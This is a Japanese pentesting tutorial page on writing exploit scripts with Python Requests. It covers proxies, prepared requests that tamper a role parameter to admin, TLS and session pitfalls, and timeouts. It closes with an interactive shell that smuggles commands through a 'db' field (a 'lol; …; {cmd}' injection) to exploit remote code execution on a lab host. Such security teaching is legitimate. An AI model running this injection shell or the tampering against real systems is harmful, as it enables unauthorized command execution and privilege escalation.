# <span class="translation-source-anchor" id="web-requests"></span>Webリクエスト

{{#include ../../banners/hacktricks-training.md}}

## Python Requests

これらの例では、Requestsで文書化されているリクエスト引数、レスポンスプロパティ、マルチパートファイルタプル、セッションを使用します。<sup>[[1]](#references)</sup> `verify=False`の例ではTLS証明書の検証を無効にするため、管理されたテスト環境に限って使用してください。<sup>[[1]](#references)</sup>

```python
import random
import re
import string

import requests

url = "http://example.com:80/some/path.php"
params = {"p1":"value1", "p2":"value2"}
headers = {"User-Agent": "fake User Agent", "Fake header": "True value"}
cookies = {"PHPSESSID": "1234567890abcdef", "FakeCookie123": "456"}
proxies = {'http':'http://127.0.0.1:8080','https':'http://127.0.0.1:8080'}

#Regular Get requests sending parameters (params)
gr = requests.get(url, params=params, headers=headers, cookies=cookies, verify=False, allow_redirects=True)

code = gr.status_code
ret_headers = gr.headers
body_byte = gr.content
body_text = gr.text
ret_cookies = gr.cookies
is_redirect = gr.is_redirect
is_permanent_redirect = gr.is_permanent_redirect
float_seconds = gr.elapsed.total_seconds()

#Regular Post requests sending parameters (data)
pr = requests.post(url, data=params, headers=headers, cookies=cookies, verify=False, allow_redirects=True, proxies=proxies)

#Json Post requests sending parameters(json)
pr = requests.post(url, json=params, headers=headers, cookies=cookies, verify=False, allow_redirects=True, proxies=proxies)

#Post request sending a file(files) and extra values
filedict = {"<FILE_PARAMETER_NAME>" : ("filename.png", open("filename.png", 'rb').read(), "image/png")}
pr = requests.post(url, data={"submit": "submit"}, files=filedict)

#Useful for presenting results in boolean/time based injections
print(f"\rflag: {flag}{char}", end="")




##### Example Functions
target = "http://10.10.10.10:8000"
proxies = {}
s = requests.Session()

def register(username, password):
    resp = s.post(target + "/register", data={"username":username, "password":password, "submit": "Register"}, proxies=proxies, verify=0)
    return resp

def login(username, password):
    resp = s.post(target + "/login", data={"username":username, "password":password, "submit": "Login"}, proxies=proxies, verify=0)
    return resp

def get_info(name):
    resp = s.post(target + "/projects", data={"name":name, }, proxies=proxies, verify=0)
    guid = re.match('<a href="\/info\/([^"]*)">' + name + '</a>', resp.text)[1]
    return guid

def upload(guid, filename, data):
    resp = s.post(target + "/upload/" + guid, data={"submit": "upload"}, files={"file":(filename, data)}, proxies=proxies, verify=0)
    guid = re.match('"' + filename + '": "([^"]*)"', resp.text)[1]
    return guid

def json_search(guid, search_string):
    resp = s.post(target + "/api/search/" + guid + "/", json={"search":search_string}, headers={"Content-Type": "application/json"}, proxies=proxies, verify=0)
    return resp.json()

def get_random_string(guid, path):
    return ''.join(random.choice(string.ascii_letters) for i in range(10))
```

## <span class="translation-source-anchor" id="prepared-requests-for-payload-control"></span>ペイロードを制御するためのPreparedリクエスト

`PreparedRequest`を使うと、送信前に最終的なURL、ヘッダー、エンコード済みの本文を確認できます。セッションのCookieや認証を適用する必要がある場合は、`Session.prepare_request()`を使って作成します（`Request.prepare()`ではなく）。Preparedフローでも環境変数のプロキシ／CA設定を反映する必要がある場合は、`merge_environment_settings()`を使って明示的にマージします。<sup>[[1]](#references)</sup>

```python
s = requests.Session()
req = requests.Request("POST", url, data=b"role=user")
prepped = s.prepare_request(req)
prepped.body = b"role=admin%26debug%3D1"
prepped.headers["Content-Length"] = str(len(prepped.body))

env = s.merge_environment_settings(prepped.url, {}, None, None, None)
r = s.send(prepped, timeout=(3.05, 15), allow_redirects=False, **env)
print(r.request.headers)
print(r.request.body)
```

これは、エクスプロイトで標準外のエンコーディングが必要な場合や、構築したペイロードと`response.request`に格納されたリクエストを比較する場合に役立ちます。ただし、これは生のHTTPを扱うための機能ではありません。Requestsはヘッダーを大文字・小文字を区別しないマッピングで保持するため、同じ名前を割り当てると以前の値が置き換えられます。不正なリクエスト行や、[HTTPリクエストスマグリングのテスト](../../pentesting-web/http-request-smuggling/README.md)で必要となる、値の異なる重複した`Content-Length`/`Transfer-Encoding`フィールドには、より低レベルの送信手段を使用してください。<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="session-isolation-implicit-credentials-and-tls-state"></span>セッションの分離、暗黙の認証情報、TLSの状態

セッションは既定で環境設定を信頼します。認証情報を明示的に指定しない場合、Requestsは`.netrc`からBasic認証の認証情報を取得することがあります。また、環境変数からプロキシ設定やCAバンドルのパスを読み込むこともあります。攻撃者が制御するURLを取得するスクリプトでは、こうした暗黙の入力を無効にし、意図したラボ用プロキシ／CAだけを明示的に設定してください。2.32.4より前のリリースでは、悪意を持って細工されたURLを指定すると、誤ったホストの`.netrc`認証情報が選択される可能性がありました。アップグレードできない場合の回避策として、`Session.trust_env = False`が文書化されています。<sup>[[1]](#references)[[4]](#references)</sup>

```python
s = requests.Session()
s.trust_env = False
s.verify = "/path/to/lab-ca.pem"  # Prefer a lab CA over verify=False
s.proxies = {
    "http": "http://127.0.0.1:8080",
    "https": "http://127.0.0.1:8080",
}
```

`verify=False`を使うセッションは、TLS検証を必須とするセッションから分離してください。Requests 2.32.0より前では、最初に`verify=False`で開いた接続が、`verify=True`を指定した後続の同一オリジンへのリクエストにも再利用されることがありました。アップグレードすればこの接続プールの状態に関する問題は解消されますが、分離しておくとエクスプロイトスクリプトの監査も容易になります。<sup>[[5]](#references)</sup>

## <span class="translation-source-anchor" id="reliable-exploit-loops"></span>信頼性の高いエクスプロイトループ

Requestsには既定のタイムアウトがありません。`(connect, read)`タイムアウトは、全体の実時間による期限ではありません。readの値は、受信したバイト間でクライアントが待つ時間を制限します。ターゲットが`Location`を制御する場合は、自動リダイレクトを無効にし、新しいリクエストを送信する前に各ホップを検証してください。リダイレクトを有効にする場合は、`response.history`を確認します。大容量または悪意のあるレスポンスには`stream=True`を指定し、上限を設けたチャンク単位で反復処理してください。また、コンテキストマネージャーを使ってレスポンスを閉じ、接続プール内の接続を解放します。<sup>[[1]](#references)</sup>

```python
limit = 2 * 1024 * 1024
body = bytearray()

with s.get(url, timeout=(3.05, 10), allow_redirects=False, stream=True) as r:
    print(r.status_code, r.headers.get("Location"))
    for chunk in r.iter_content(64 * 1024):
        if len(body) + len(chunk) > limit:
            raise ValueError("response exceeds limit")
        body.extend(chunk)
```

## <span class="translation-source-anchor" id="python-cmd-to-exploit-an-rce"></span>RCEを悪用するPythonコマンド

このコマンドループは、Pythonの`Cmd`をサブクラス化します。`default`メソッドは認識されないコマンドプレフィックスを処理し、`cmdloop`は入力行をディスパッチします。また、`re.DOTALL`により抽出パターンが改行をまたいで一致します。<sup>[[2]](#references)[[3]](#references)</sup>

```python
import requests
import re
from cmd import Cmd

class Terminal(Cmd):
    prompt = "Inject => "

    def default(self, args):
        output = RunCmd(args)
        print(output)

def RunCmd(cmd):
    data = { 'db': f'lol; echo -n "MYREGEXP"; {cmd}; echo -n "MYREGEXP2"' }
    r = requests.post('http://10.10.10.127/select', data=data)
    page = r.text
    m = re.search('MYREGEXP(.*?)MYREGEXP2', page, re.DOTALL)
    if m:
        return m.group(1)
    else:
        return 1


term = Terminal()
term.cmdloop()
```



## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [Requests開発者向けインターフェース](https://requests.readthedocs.io/en/stable/api/)
- [2] [Python `cmd` — 行指向けコマンドインタープリターのサポート](https://docs.python.org/3/library/cmd.html)
- [3] [Python `re` — 正規表現操作](https://docs.python.org/3/library/re.html)
- [4] [悪意のあるURLを介した`.netrc`認証情報の漏えいに対してRequestsが脆弱](https://github.com/psf/requests/security/advisories/GHSA-9hjg-9r4m-mvj7)
- [5] [`Session`を指定して最初のリクエストを送信した後、Requestsの`verify=False`オブジェクトがリクエストを検証しない](https://github.com/psf/requests/security/advisories/GHSA-9wx4-h78v-vm56)
{{#include ../../banners/hacktricks-training.md}}
